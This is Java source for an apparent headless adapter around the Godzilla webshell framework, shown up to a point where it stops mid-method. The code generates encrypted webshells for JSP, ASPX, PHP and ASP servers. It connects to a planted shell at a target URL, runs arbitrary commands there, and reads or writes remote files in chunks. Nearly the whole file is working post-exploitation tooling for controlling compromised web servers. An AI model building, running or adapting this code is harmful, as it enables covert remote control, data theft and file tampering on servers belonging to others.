// GodzillaBridge is Ghoul's own headless adapter over the GSL5 jar. It speaks a
// small JSON file request/response protocol to the Go driver in this package.
// All GSL5 protocol, cryptor and payload behavior stays in the jar; this class
// only wires shell configuration, phase reporting and file/command helpers.
import core.ApplicationContext;
import core.imp.Cryption;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.shellprocessor.StartProcessor;
import core.ui.component.dialog.GOptionPane;
import shells.channel.HttpRequestChannel;

import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLParameters;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.PrintStream;
import java.lang.reflect.Field;
import java.net.InetSocketAddress;
import java.net.URL;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.LinkedList;
import java.util.List;
import java.util.Locale;
import java.util.Map;

public final class GodzillaBridge {
    private static final int MAX_ERROR = 600;
    private static final int MAX_BASICS = 4096;
    private static final long READ_CHUNK_THRESHOLD = 2L * 1024L * 1024L;
    private static final int READ_CHUNK_BYTES = 512 * 1024;
    private static final long WRITE_CHUNK_THRESHOLD = 1024L * 1024L;
    private static final int WRITE_CHUNK_BYTES = 512 * 1024;
    private static final long MAX_FILE_BYTES = 32L * 1024L * 1024L;

    private static final Map<String, String> CRYPTOR_ALIASES = new HashMap<String, String>();
    private static final Map<String, String> PAYLOAD_ALIASES = new HashMap<String, String>();
    private static final List<String> CONTAINERS = Arrays.asList("jsp", "jspx", "aspx", "ashx", "php", "asp");
    private static final List<String> SECRETS = new ArrayList<String>();
    private static boolean runtimeReady;

    static {
        CRYPTOR_ALIASES.put("phpxor", "phpevalxorbase64");
        CRYPTOR_ALIASES.put("phpevalxor", "phpevalxorbase64");
        CRYPTOR_ALIASES.put("phpaesxor", "phpaesxorbase64");
        CRYPTOR_ALIASES.put("aspxor", "aspxorbase64");
        CRYPTOR_ALIASES.put("aspxorbae64", "aspxorbase64");
        CRYPTOR_ALIASES.put("cshapaesbase64", "csharpaesbase64");
        CRYPTOR_ALIASES.put("cshapaesraw", "csharpaesraw");
        PAYLOAD_ALIASES.put("java", "javadynamicpayload");
        PAYLOAD_ALIASES.put("jsp", "javadynamicpayload");
        PAYLOAD_ALIASES.put("jspx", "javadynamicpayload");
        PAYLOAD_ALIASES.put("csharp", "csharpdynamicpayload");
        PAYLOAD_ALIASES.put("c#", "csharpdynamicpayload");
        PAYLOAD_ALIASES.put("dotnet", "csharpdynamicpayload");
        PAYLOAD_ALIASES.put("aspx", "csharpdynamicpayload");
        PAYLOAD_ALIASES.put("ashx", "csharpdynamicpayload");
        PAYLOAD_ALIASES.put("php", "phpdynamicpayload");
        PAYLOAD_ALIASES.put("asp", "aspdynamicpayload");
        PAYLOAD_ALIASES.put("netcore", "netcoredynamicpayload");
        PAYLOAD_ALIASES.put("nodejs", "nodejsdynamicpayload");
        PAYLOAD_ALIASES.put("node", "nodejsdynamicpayload");
        PAYLOAD_ALIASES.put("c", "cpayload");
    }

    private GodzillaBridge() {
    }

    public static void main(String[] args) {
        PrintStream stdout = System.out;
        System.setOut(System.err); // GSL5 logs to stdout; keep stdout for one JSON document
        Object result;
        try {
            if (args == null || args.length < 1) {
                result = errorResult("unknown", "configure", "invalid_options", "missing request file argument", "", "", "", "");
            } else {
                String text = new String(Files.readAllBytes(Paths.get(args[0])), StandardCharsets.UTF_8);
                Object parsed = Json.parse(text);
                if (!(parsed instanceof Map)) {
                    throw new IllegalArgumentException("request root must be a JSON object");
                }
                @SuppressWarnings("unchecked")
                Map<String, Object> req = (Map<String, Object>) parsed;
                result = dispatch(req);
            }
        } catch (Throwable t) {
            result = errorResult("unknown", "configure", "internal_error", "Godzilla bridge failed: " + describe(t), describe(t), "", "", "");
        }
        stdout.println(Json.stringify(result));
        stdout.flush();
    }

    private static Map<String, Object> dispatch(Map<String, Object> req) {
        String op = str(req, "operation", "").trim().toLowerCase(Locale.ROOT);
        if ("help".equals(op)) return help();
        if ("catalog".equals(op)) return catalog();
        if ("probe".equals(op)) return probe(req);
        if ("generate".equals(op)) return generate(req);
        if ("exec".equals(op)) return exec(req);
        if ("read".equals(op)) return read(req);
        if ("write".equals(op)) return write(req);
        return errorResult(op, "configure", "invalid_options", "unsupported bridge operation: " + op, "", "", "", "");
    }

    private static synchronized void prepareRuntime() {
        if (runtimeReady) return;
        try {
            GOptionPane.SUPPRESS_UI = true; // never open Swing dialogs / block headless runs
        } catch (Throwable ignored) {
        }
        ApplicationContext.init();
        runtimeReady = true;
    }

    // ---------------- operations ----------------

    private static Map<String, Object> catalog() {
        try {
            prepareRuntime();
            String[] payloads = ApplicationContext.getAllPayload();
            if (payloads == null) payloads = new String[0];
            Arrays.sort(payloads);
            List<Object> outPayloads = new ArrayList<Object>();
            List<String> flat = new ArrayList<String>();
            for (int i = 0; i < payloads.length; i++) {
                String payload = payloads[i];
                String[] cryptors = ApplicationContext.getAllCryption(payload);
                if (cryptors == null) cryptors = new String[0];
                Arrays.sort(cryptors);
                Map<String, Object> item = new LinkedHashMap<String, Object>();
                item.put("payload", payload);
                item.put("cryptors", new ArrayList<String>(Arrays.asList(cryptors)));
                outPayloads.add(item);
                flat.addAll(Arrays.asList(cryptors));
            }
            Collections.sort(flat);
            List<String> encodings = new ArrayList<String>();
            try {
                String[] types = ApplicationContext.getAllEncodingTypes();
                if (types != null) encodings.addAll(Arrays.asList(types));
            } catch (Throwable ignored) {
            }
            Map<String, Object> out = okResult("catalog");
            out.put("release_tag", ApplicationContext.RELEASE_TAG);
            out.put("version", ApplicationContext.VERSION);
            out.put("payloads", outPayloads);
            out.put("cryptors", flat);
            out.put("encodings", encodings);
            return out;
        } catch (Throwable t) {
            return errorResult("catalog", "configure", "official_unavailable", "failed to read official protocol catalog", describe(t), "", "", "");
        }
    }

    private static Map<String, Object> help() {
        Map<String, Object> out = okResult("help");
        out.put("status", "help");
        out.put("protocols", Arrays.asList("auto", "official"));
        out.put("tls_verify_default", Boolean.TRUE);
        Map<String, Object> timeout = new LinkedHashMap<String, Object>();
        timeout.put("min", Double.valueOf(0.5));
        timeout.put("max", Double.valueOf(120.0));
        timeout.put("default", Double.valueOf(10.0));
        out.put("timeout_seconds", timeout);
        out.put("containers", new ArrayList<String>(CONTAINERS));
        Map<String, Object> defaults = new LinkedHashMap<String, Object>();
        defaults.put("jsp", "JavaAesBase64");
        defaults.put("jspx", "JavaAesBase64");
        defaults.put("aspx", "CSharpEvalAesBase64");
        defaults.put("ashx", "CSharpAesBase64");
        defaults.put("php", "PhpXor");
        defaults.put("asp", "AspXorBase64");
        out.put("default_cryptors", defaults);
        Map<String, Object> parameters = new LinkedHashMap<String, Object>();
        parameters.put("url", "http/https target webshell URL; no userinfo; CR/LF rejected");
        parameters.put("password", "Godzilla webshell password field name");
        parameters.put("secret_key", "Godzilla communication key (never echoed back)");
        parameters.put("payload", "optional gsl5 payload name; derived from cryptor when omitted");
        parameters.put("cryptor", "cryptor name or alias; default JavaAesBase64");
        parameters.put("encoding", "target output encoding; default UTF-8");
        parameters.put("headers", "optional object of extra HTTP headers; no CR/LF");
        parameters.put("timeout", "connect/read timeout seconds, 0.5-120, default 10");
        parameters.put("tls_verify", "boolean, default true; false skips certificate verification");
        parameters.put("protocol", "auto or official only; simplified is not supported");
        out.put("parameters", parameters);
        out.put("operations", Arrays.asList("list", "help", "test", "generate", "exec", "read", "write"));
        out.put("notes", Arrays.asList(
            "auto and official both use the official gsl5.jar implementation; no simplified fallback",
            "probe failures report phase, java_error and key_fingerprint (audit only)",
            "password and secret_key are never returned unless include_secret is explicitly true (generate only)"
        ));
        return out;
    }

    private static Map<String, Object> probe(Map<String, Object> req) {
        resetSecrets();
        String password = str(req, "password", "");
        String secretKey = str(req, "secret_key", "");
        registerSecret(password);
        registerSecret(secretKey);
        String keyFp = keyFingerprint(secretKey);
        ShellRequest sr = null;
        try {
            sr = parseShellRequest(req);
            ShellSession ss = openShell(sr);
            String basics;
            try {
                basics = ss.payload.getBasicsInfo();
            } catch (Throwable t) {
                throw new BridgeError("basics_info", "protocol_error", "获取目标基础信息失败（basics_info）", describe(t));
            }
            boolean alive;
            try {
                alive = ss.payload.isAlive();
            } catch (Throwable t) {
                throw new BridgeError("alive", "protocol_error", "读取目标会话活性失败（alive）", describe(t));
            }
            if (basics == null) basics = "";
            if (!alive) {
                throw new BridgeError("alive", "protocol_error", "Godzilla payload 返回的会话未激活（alive=false）", "");
            }
            Map<String, Object> out = okResult("probe");
            out.put("status", "connected");
            out.put("connected", Boolean.TRUE);
            out.put("phase", "alive");
            out.put("alive", Boolean.TRUE);
            out.put("key_fingerprint", keyFp);
            out.put("payload", sr.payloadName);
            out.put("cryptor", sr.cryptorName);
            out.put("basics_info", truncate(redact(basics), MAX_BASICS));
            return out;
        } catch (BridgeError e) {
            return errorResult("probe", e.phase, e.code, redact(e.message), redact(e.javaError), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        } catch (Throwable t) {
            return errorResult("probe", "configure", "internal_error", "Godzilla 探测异常", describe(t), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        }
    }

    private static Map<String, Object> generate(Map<String, Object> req) {
        resetSecrets();
        String password = str(req, "password", "");
        String secretKey = str(req, "secret_key", "");
        registerSecret(password);
        registerSecret(secretKey);
        String keyFp = keyFingerprint(secretKey);
        String container = normalizeContainer(str(req, "container", ""));
        String cryptorRaw = str(req, "cryptor", "");
        String payloadRaw = str(req, "payload", "");
        String encoding = str(req, "encoding", "UTF-8").trim();
        if (encoding.isEmpty()) encoding = "UTF-8";
        String outputName = str(req, "output_name", str(req, "name", "")).trim();
        boolean includeSecret = bool(req, "include_secret", false);
        try {
            if (password.isEmpty()) throw new BridgeError("configure", "invalid_options", "password 不能为空", "");
            if (secretKey.isEmpty()) throw new BridgeError("configure", "invalid_options", "secret_key 不能为空", "");
            validateSecretValue(password, "password");
            validateSecretValue(secretKey, "secret_key");
            validateSecretValue(outputName, "output_name");
            if (!CONTAINERS.contains(container)) {
                throw new BridgeError("configure", "unsupported_container", "不支持的容器: " + (container.isEmpty() ? "(空)" : container) + "，支持 jsp/jspx/aspx/ashx/php/asp", "");
            }
            try {
                Charset.forName(encoding);
            } catch (Throwable t) {
                throw new BridgeError("configure", "invalid_options", "不支持的 encoding: " + encoding, "");
            }
            prepareRuntime();
            String defaultCryptor = defaultCryptorFor(container);
            String[] resolved = resolveProtocol(cryptorRaw.trim().isEmpty() ? defaultCryptor : cryptorRaw, payloadRaw);
            String payloadName = resolved[0];
            String cryptorName = resolved[1];
            if (!generateCombinationAllowed(container, payloadName, cryptorName)) {
                throw new BridgeError("configure", "unsupported_combination", "官方生成器不支持该组合: container=" + container + " payload=" + payloadName + " cryptor=" + cryptorName, "");
            }
            Payload payload = ApplicationContext.getPayload(payloadName);
            Cryption cryption = ApplicationContext.getCryption(payloadName, cryptorName);
            if (payload == null) throw new BridgeError("configure", "unsupported_payload", "不支持的 payload: " + payloadName, "");
            if (cryption == null) throw new BridgeError("configure", "unsupported_cryptor", "不支持的 cryptor: " + cryptorName, "");
            byte[] content;
            try {
                setSuffix(cryption, container);
                StartProcessor.setAutoProcessor("none");
                content = cryption.generate(password, secretKey);
                if (content != null && content.length > 0) {
                    content = StartProcessor.process(content, container);
                }
            } catch (Throwable t) {
                throw new BridgeError("generate", "generate_failed", "官方生成器执行失败", describe(t));
            } finally {
                try {
                    StartProcessor.clearAutoProcessor();
                } catch (Throwable ignored) {
                }
            }
            if (content == null || content.length == 0) {
                throw new BridgeError("generate", "generate_failed", "官方生成器返回空内容（容器/加密器组合不支持生成）", "");
            }
            Map<String, Object> out = okResult("generate");
            out.put("status", "generated");
            out.put("container", container);
            out.put("payload", payloadName);
            out.put("cryptor", cryptorName);
            out.put("encoding", encoding);
            if (!outputName.isEmpty()) out.put("output_name", outputName);
            out.put("content_base64", Base64.getEncoder().encodeToString(content));
            out.put("size", Integer.valueOf(content.length));
            out.put("sha256", sha256Hex(content));
            out.put("key_fingerprint", keyFp);
            if (includeSecret) {
                out.put("password", password);
                out.put("secret_key", secretKey);
            }
            return out;
        } catch (BridgeError e) {
            return errorResult("generate", e.phase, e.code, redact(e.message), redact(e.javaError), keyFp, "", "");
        } catch (Throwable t) {
            return errorResult("generate", "generate", "internal_error", "Godzilla 生成异常", describe(t), keyFp, "", "");
        }
    }

    private static Map<String, Object> exec(Map<String, Object> req) {
        resetSecrets();
        String password = str(req, "password", "");
        String secretKey = str(req, "secret_key", "");
        registerSecret(password);
        registerSecret(secretKey);
        String keyFp = keyFingerprint(secretKey);
        ShellRequest sr = null;
        try {
            sr = parseShellRequest(req);
            String command = str(req, "command", "");
            if (command.trim().isEmpty()) throw new BridgeError("configure", "invalid_options", "command 不能为空", "");
            ShellSession ss = openShell(sr);
            String stdout;
            try {
                stdout = ss.payload.execCommand(command);
            } catch (Throwable t) {
                throw new BridgeError("exec", "exec_failed", "目标命令执行失败", describe(t));
            }
            if (stdout == null) stdout = "";
            Map<String, Object> out = okResult("exec");
            out.put("phase", "alive");
            out.put("stdout", truncate(stdout, 8 * 1024 * 1024));
            out.put("key_fingerprint", keyFp);
            out.put("payload", sr.payloadName);
            out.put("cryptor", sr.cryptorName);
            return out;
        } catch (BridgeError e) {
            return errorResult("exec", e.phase, e.code, redact(e.message), redact(e.javaError), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        } catch (Throwable t) {
            return errorResult("exec", "exec", "internal_error", "Godzilla 执行异常", describe(t), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        }
    }

    private static Map<String, Object> read(Map<String, Object> req) {
        resetSecrets();
        String password = str(req, "password", "");
        String secretKey = str(req, "secret_key", "");
        registerSecret(password);
        registerSecret(secretKey);
        String keyFp = keyFingerprint(secretKey);
        ShellRequest sr = null;
        try {
            sr = parseShellRequest(req);
            String path = str(req, "path", "");
            validatePath(path);
            ShellSession ss = openShell(sr);
            byte[] data;
            try {
                long size = -1L;
                try {
                    size = ss.payload.getFileSize(path);
                } catch (Throwable ignored) {
                }
                if (size > MAX_FILE_BYTES) {
                    throw new BridgeError("read", "file_too_large", "目标文件超过读取上限 " + MAX_FILE_BYTES + " 字节（fileSize=" + size + "）", "");
                }
                if (size > READ_CHUNK_THRESHOLD) {
                    ByteArrayOutputStream buffer = new ByteArrayOutputStream();
                    long offset = 0L;
                    while (offset < size) {
                        int want = (int) Math.min((long) READ_CHUNK_BYTES, size - offset);
                        byte[] part = ss.payload.bigFileDownload(path, offset, want);
                        if (part == null || part.length == 0) {
                            throw new BridgeError("read", "read_failed", "分块读取失败：位置 " + offset + " 返回空数据（readByteNum=" + want + "）", "");
                        }
                        buffer.write(part);
                        offset += part.length;
                        if (part.length < want) break;
                    }
                    data = buffer.toByteArray();
                } else {
                    data = ss.payload.downloadFile(path);
                }
            } catch (BridgeError e) {
                throw e;
            } catch (Throwable t) {
                throw new BridgeError("read", "read_failed", "读取目标文件失败", describe(t));
            }
            if (data == null) throw new BridgeError("read", "read_failed", "读取目标文件失败：响应为空", "");
            if ((long) data.length > MAX_FILE_BYTES) {
                throw new BridgeError("read", "file_too_large", "目标文件超过读取上限 " + MAX_FILE_BYTES + " 字节", "");
            }
            Map<String, Object> out = okResult("read");
            out.put("phase", "alive");
            out.put("path", path);
            out.put("size", Integer.valueOf(data.length));
            out.put("sha256", sha256Hex(data));
            out.put("content_base64", Base64.getEncoder().encodeToString(data));
            out.put("key_fingerprint", keyFp);
            out.put("payload", sr.payloadName);
            out.put("cryptor", sr.cryptorName);
            return out;
        } catch (BridgeError e) {
            return errorResult("read", e.phase, e.code, redact(e.message), redact(e.javaError), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        } catch (Throwable t) {
            return errorResult("read", "read", "internal_error", "Godzilla 读取异常", describe(t), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        }
    }

    private static Map<String, Object> write(Map<String, Object> req) {
        resetSecrets();
        String password = str(req, "password", "");
        String secretKey = str(req, "secret_key", "");
        registerSecret(password);
        registerSecret(secretKey);
        String keyFp = keyFingerprint(secretKey);
        ShellRequest sr = null;
        try {
            sr = parseShellRequest(req);
            String path = str(req, "path", "");
            validatePath(path);
            byte[] data;
            try {
                data = Base64.getDecoder().decode(str(req, "data_base64", ""));
            } catch (Throwable t) {
                throw new BridgeError("configure", "invalid_options", "data_base64 不是有效的 Base64", "");
            }
            if ((long) data.length > MAX_FILE_BYTES) {
                throw new BridgeError("write", "file_too_large", "写入数据超过上限 " + MAX_FILE_BYTES + " 字节", "");
            }
            ShellSession ss = openShell(sr);
            try {
                if ((long) data.length > WRITE_CHUNK_THRESHOLD) {
                    try {
                        ss.payload.deleteFile(path);
                    } catch (Throwable ignored) {
                    }
                    long offset = 0L;
                    while (offset < (long) data.length) {
                        int n = (int) Math.min((long) WRITE_CHUNK_BYTES, (long) data.length - offset);
                        byte[] chunk = Arrays.copyOfRange(data, (int) offset, (int) offset + n);
                        String res = ss.payload.bigFileUpload(path, offset, chunk);
                        if (res == null || !"ok".equalsIgnoreCase(res.trim())) {
                            throw new BridgeError("write", "write_failed", "分块写入失败（offset=" + offset + "）: " + redact(res), "");
                        }
                        offset += n;
                    }
                } else {
                    boolean ok = ss.payload.uploadFile(path, data);
                    if (!ok) throw new BridgeError("write", "write_failed", "写入目标文件失败（uploadFile 未返回 ok）", "");
                }
            } catch (BridgeError e) {
                throw e;
            } catch (Throwable t) {
                throw new BridgeError("write", "write_failed", "写入目标文件失败", describe(t));
            }
            Map<String, Object> out = okResult("write");
            out.put("phase", "alive");
            out.put("path", path);
            out.put("bytes", Integer.valueOf(data.length));
            out.put("sha256", sha256Hex(data));
            out.put("key_fingerprint", keyFp);
            out.put("payload", sr.payloadName);
            out.put("cryptor", sr.cryptorName);
            return out;
        } catch (BridgeError e) {
            return errorResult("write", e.phase, e.code, redact(e.message), redact(e.javaError), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        } catch (Throwable t) {
            return errorResult("write", "write", "internal_error", "Godzilla 写入异常", describe(t), keyFp, payloadOf(sr, req), cryptorOf(sr, req));
        }
    }

    // ---------------- shell wiring ----------------

    private static final class ShellRequest {
        String rawUrl = "";
        String password = "";
        String secretKey = "";
        String payloadRaw = "";
        String cryptorRaw = "";
        String payloadName = "";
        String cryptorName = "";
        String encoding = "UTF-8";
        double timeoutSeconds = 10.0;
        boolean verifyTls = true;
        LinkedHashMap<String, LinkedList<String>> headers = new LinkedHashMap<String, LinkedList<String>>();
    }

    private static final class ShellSession {
        final ShellEntity shell;
        final Payload payload;
        final Cryption cryption;

        ShellSession(ShellEntity shell, Payload payload, Cryption cryption) {
            this.shell = shell;
            this.payload = payload;
            this.cryption = cryption;
        }
    }

    private static ShellRequest parseShellRequest(Map<String, Object> req) throws BridgeError {
        ShellRequest sr = new ShellRequest();
        sr.rawUrl = str(req, "url", "").trim();
        sr.password = str(req, "password", "");
        sr.secretKey = str(req, "secret_key", "");
        sr.payloadRaw = str(req, "payload", "").trim();
        sr.cryptorRaw = str(req, "cryptor", "").trim();
        sr.encoding = str(req, "encoding", "UTF-8").trim();
        if (sr.encoding.isEmpty()) sr.encoding = "UTF-8";
        sr.timeoutSeconds = num(req, "timeout", 10.0);
        if (Double.isNaN(sr.timeoutSeconds) || sr.timeoutSeconds < 0.5 || sr.timeoutSeconds > 120.0) {
            throw new BridgeError("configure", "invalid_options", "timeout 必须在 0.5-120 秒之间", "");
        }
        sr.verifyTls = bool(req, "verify_tls", true);
        String protocol = str(req, "protocol", "auto").trim().toLowerCase(Locale.ROOT);
        if (protocol.isEmpty()) protocol = "auto";
        if (!"auto".equals(protocol) && !"official".equals(protocol)) {
            throw new BridgeError("configure", "invalid_options", "protocol 仅支持 auto/official（不提供 simplified 简化马，也不会降级）", "");
        }
        parseHeaders(req.get("headers"), sr.headers);
        if (sr.rawUrl.isEmpty()) throw new BridgeError("configure", "invalid_options", "url 不能为空", "");
        if (sr.rawUrl.length() > 8192 || containsControl(sr.rawUrl)) {
            throw new BridgeError("configure", "invalid_options", "url 格式不合法", "");
        }
        try {
            URL parsed = new URL(sr.rawUrl);
            String scheme = parsed.getProtocol() == null ? "" : parsed.getProtocol().toLowerCase(Locale.ROOT);
            if (!"http".equals(scheme) && !"https".equals(scheme)) {
                throw new BridgeError("configure", "invalid_options", "url 仅允许 http/https 地址", "");
            }
            if (parsed.getHost() == null || parsed.getHost().isEmpty()) {
                throw new BridgeError("configure", "invalid_options", "url 缺少主机名", "");
            }
            if (parsed.getUserInfo() != null && !parsed.getUserInfo().isEmpty()) {
                throw new BridgeError("configure", "invalid_options", "url 不允许包含用户名或密码", "");
            }
        } catch (BridgeError e) {
            throw e;
        } catch (Throwable t) {
            throw new BridgeError("configure", "invalid_options", "url 仅允许有效的 http/https 地址", "");
        }
        if (sr.password.isEmpty()) throw new BridgeError("configure", "invalid_options", "password 不能为空", "");
        if (sr.secretKey.isEmpty()) throw new BridgeError("configure", "invalid_options", "secret_key 不能为空", "");
        validateSecretValue(sr.password, "password");
        validateSecretValue(sr.secretKey, "secret_key");
        prepareRuntime();
        String[] resolved = resolveProtocol(sr.cryptorRaw, sr.payloadRaw);
        sr.payloadName = resolved[0];
        sr.cryptorName = resolved[1];
        return sr;
    }

    private static ShellSession openShell(ShellRequest sr) throws BridgeError {
        prepareRuntime();
        Payload payload = ApplicationContext.getPayload(sr.payloadName);
        if (payload == null) {
            throw new BridgeError("configure", "unsupported_payload", "gsl5.jar 不支持 payload: " + sr.payloadName, "");
        }
        Cryption cryption = ApplicationContext.getCryption(sr.payloadName, sr.cryptorName);
        if (cryption == null) {
            throw new BridgeError("configure", "unsupported_cryptor", "gsl5.jar 不支持 cryptor: " + sr.cryptorName + "（payload=" + sr.payloadName + "）", "");
        }
        ShellEntity shell = new ShellEntity();
        shell.setUrl(sr.rawUrl);
        shell.setPassword(sr.password);
        shell.setSecretKey(sr.secretKey);
        shell.setPayload(sr.payloadName);
        shell.setCryption(sr.cryptorName);
        shell.setEncoding(sr.encoding);
        int timeoutMs = timeoutMillis(sr.timeoutSeconds);
        shell.setConnTimeout(timeoutMs);
        shell.setReadTimeout(timeoutMs);
        shell.setMaxErrRetry(1);
        shell.setUseCache(false);
        if (!sr.headers.isEmpty()) shell.setHeaders(sr.headers);
        boolean httpsTarget = sr.rawUrl.toLowerCase(Locale.ROOT).startsWith("https://");
        if (sr.verifyTls && httpsTarget) {
            try {
                verifyTlsPreflight(sr.rawUrl, timeoutMs);
                installVerifyingSocketFactory(shell);
            } catch (Throwable t) {
                throw new BridgeError("payload_test", "protocol_error", "TLS 证书校验失败（verify_tls=true；自签名/不受信证书或主机名不匹配）", describe(t));
            }
        }
        shell.setPayloadModel(payload);
        try {
            setCryptionModel(shell, cryption);
        } catch (Throwable t) {
            throw new BridgeError("configure", "protocol_error", "Godzilla 加密器模型绑定失败", describe(t));
        }
        try {
            cryption.init(shell);
        } catch (Throwable t) {
            throw new BridgeError("cryptor_init", "protocol_error", "Godzilla 加密器初始化失败（cryptor_init）", describe(t));
        }
        try {
            if (!cryption.check()) {
                throw new BridgeError("cryptor_check", "protocol_error", "Godzilla 加密器校验失败（cryptor_check）", "");
            }
        } catch (BridgeError e) {
            throw e;
        } catch (Throwable t) {
            throw new BridgeError("cryptor_check", "protocol_error", "Godzilla 加密器校验异常（cryptor_check）", describe(t));
        }
        try {
            payload.init(shell);
        } catch (Throwable t) {
            throw new BridgeError("payload_init", "protocol_error", "Godzilla 载荷初始化失败（payload_init）", describe(t));
        }
        boolean tested;
        try {
            tested = payload.test();
        } catch (Throwable t) {
            throw new BridgeError("payload_test", "protocol_error", "Godzilla 官方协议握手失败（payload_test）", describe(t));
        }
        if (!tested) {
            throw new BridgeError("payload_test", "protocol_error", "Godzilla 官方协议握手失败：响应未返回有效 sessionId（payload_test；password/secret_key/payload/cryptor 不匹配，或目标不是对应 Godzilla 马）", "");
        }
        return new ShellSession(shell, payload, cryption);
    }

    private static void verifyTlsPreflight(String rawUrl, int timeoutMs) throws Exception {
        URL parsed = new URL(rawUrl);
        String host = parsed.getHost();
        if (host != null && host.startsWith("[") && host.endsWith("]")) {
            host = host.substring(1, host.length() - 1);
        }
        int port = parsed.getPort() > 0 ? parsed.getPort() : 443;
        SSLContext context = SSLContext.getInstance("TLS");
        context.init(null, null, new SecureRandom());
        SSLSocketFactory factory = context.getSocketFactory();
        SSLSocket socket = (SSLSocket) factory.createSocket();
        try {
            socket.setSoTimeout(timeoutMs);
            socket.connect(new InetSocketAddress(host, port), timeoutMs);
            SSLParameters params = socket.getSSLParameters();
            params.setEndpointIdentificationAlgorithm("HTTPS");
            socket.setSSLParameters(params);
            socket.startHandshake();
        } finally {
            try {
                socket.close();
            } catch (Throwable ignored) {
            }
        }
    }

    private static void installVerifyingSocketFactory(ShellEntity shell) throws Exception {
        SSLContext context = SSLContext.getInstance("TLS");
        context.init(null, null, new SecureRandom());
        SSLSocketFactory factory = context.getSocketFactory();
        Field field = ShellEntity.class.getDeclaredField("clientCertAuthSSLSocketFactory");
        field.setAccessible(true);
        field.set(shell, factory);
    }

    // ShellEntity keeps the active cryptor in a private field that only
    // initShellOpertion sets; the request channel and low-level request flags
    // read it back through getCryptionModule(), so bind it explicitly for the
    // phase-by-phase initialization below.
    private static void setCryptionModel(ShellEntity shell, Cryption cryption) throws Exception {
        Field field = ShellEntity.class.getDeclaredField("cryptionModel");
        field.setAccessible(true);
        field.set(shell, cryption);
    }

    private static void parseHeaders(Object raw, LinkedHashMap<String, LinkedList<String>> target) throws BridgeError {
        if (raw == null) return;
        if (!(raw instanceof Map)) throw new BridgeError("configure", "invalid_options", "headers 必须是 JSON 对象", "");
        Map<?, ?> map = (Map<?, ?>) raw;
        if (map.size() > 32) throw new BridgeError("configure", "invalid_options", "headers 最多允许 32 项", "");
        for (Map.Entry<?, ?> entry : map.entrySet()) {
            String name = entry.getKey() == null ? "" : String.valueOf(entry.getKey()).trim();
            if (name.isEmpty() || name.length() > 128 || hasHeaderNameBreaker(name)) {
                throw new BridgeError("configure", "invalid_options", "headers 包含非法名称", "");
            }
            Object value = entry.getValue();
            List<String> values = new ArrayList<String>();
            if (value instanceof List) {
                for (Object item : (List<?>) value) values.add(item == null ? "" : String.valueOf(item));
            } else {
                values.add(value == null ? "" : String.valueOf(value));
            }
            LinkedList<String> list = target.get(name);
            if (list == null) {
                list = new LinkedList<String>();
                target.put(name, list);
            }
            for (String text : values) {
                String trimmed = text == null ? "" : text.trim();
                if (trimmed.length() > 4096 || hasHeaderValueBreaker(trimmed)) {
                    throw new BridgeError("configure", "invalid_options", "headers 包含非法换行或控制字符", "");
                }
                list.add(trimmed);
            }
        }
    }

    // ---------------- protocol name resolution ----------------

    private static String[] resolveProtocol(String rawCryptor, String rawPayload) throws BridgeError {
        String cryptorRaw = rawCryptor == null ? "" : rawCryptor.trim();
        if (cryptorRaw.isEmpty()) cryptorRaw = "JavaAesBase64";
        String cryptorCanon = canonical(cryptorRaw);
        if (CRYPTOR_ALIASES.containsKey(cryptorCanon)) cryptorCanon = CRYPTOR_ALIASES.get(cryptorCanon);
        String[] payloads = ApplicationContext.getAllPayload();
        if (payloads == null) payloads = new String[0];
        Arrays.sort(payloads);
        String foundPayload = null;
        String foundCryptor = null;
        for (int i = 0; i < payloads.length && foundPayload == null; i++) {
            String[] cryptors = ApplicationContext.getAllCryption(payloads[i]);
            if (cryptors == null) continue;
            for (int j = 0; j < cryptors.length; j++) {
                if (canonical(cryptors[j]).equals(cryptorCanon)) {
                    foundPayload = payloads[i];
                    foundCryptor = cryptors[j];
                    break;
                }
            }
        }
        if (foundPayload == null) {
            throw new BridgeError("configure", "unsupported_cryptor", "gsl5.jar 不支持 cryptor: " + cryptorRaw, "");
        }
        String requested = rawPayload == null ? "" : rawPayload.trim();
        if (!requested.isEmpty()) {
            String reqCanon = canonical(requested);
            if (PAYLOAD_ALIASES.containsKey(reqCanon)) reqCanon = PAYLOAD_ALIASES.get(reqCanon);
            if (!canonical(foundPayload).equals(reqCanon)) {
                throw new BridgeError("configure", "invalid_options", "cryptor " + foundCryptor + " 仅适用于 payload " + foundPayload + "，不能指定为 " + requested, "");
            }
        }
        return new String[]{foundPayload, foundCryptor};
    }

    private static String defaultCryptorFor(String container) {
        if ("jsp".equals(container) || "jspx".equals(container)) return "JavaAesBase64";
        if ("aspx".equals(container)) return "CSharpEvalAesBase64";
        if ("ashx".equals(container)) return "CSharpAesBase64";
        if ("php".equals(container)) return "PhpXor";
        if ("asp".equals(container)) return "AspXorBase64";
        return "JavaAesBase64";
    }

    private static boolean generateCombinationAllowed(String container, String payloadName, String cryptorName) {
        String p = canonical(payloadName);
        String c = canonical(cryptorName);
        if ("javadynamicpayload".equals(p)) {
            return ("jsp".equals(container) || "jspx".equals(container)) && ("javaaesbase64".equals(c) || "javaaesraw".equals(c));
        }
        if ("csharpdynamicpayload".equals(p)) {
            if ("aspx".equals(container)) return "csharpevalaesbase64".equals(c) || "csharpaesbase64".equals(c);
            if ("ashx".equals(container)) return "csharpaesbase64".equals(c);
            return false;
        }
        if ("phpdynamicpayload".equals(p)) {
            return "php".equals(container) && ("phpevalxorbase64".equals(c) || "phpxorbase64".equals(c) || "phpxorraw".equals(c) || "phpaesxorbase64".equals(c));
        }
        if ("aspdynamicpayload".equals(p)) {
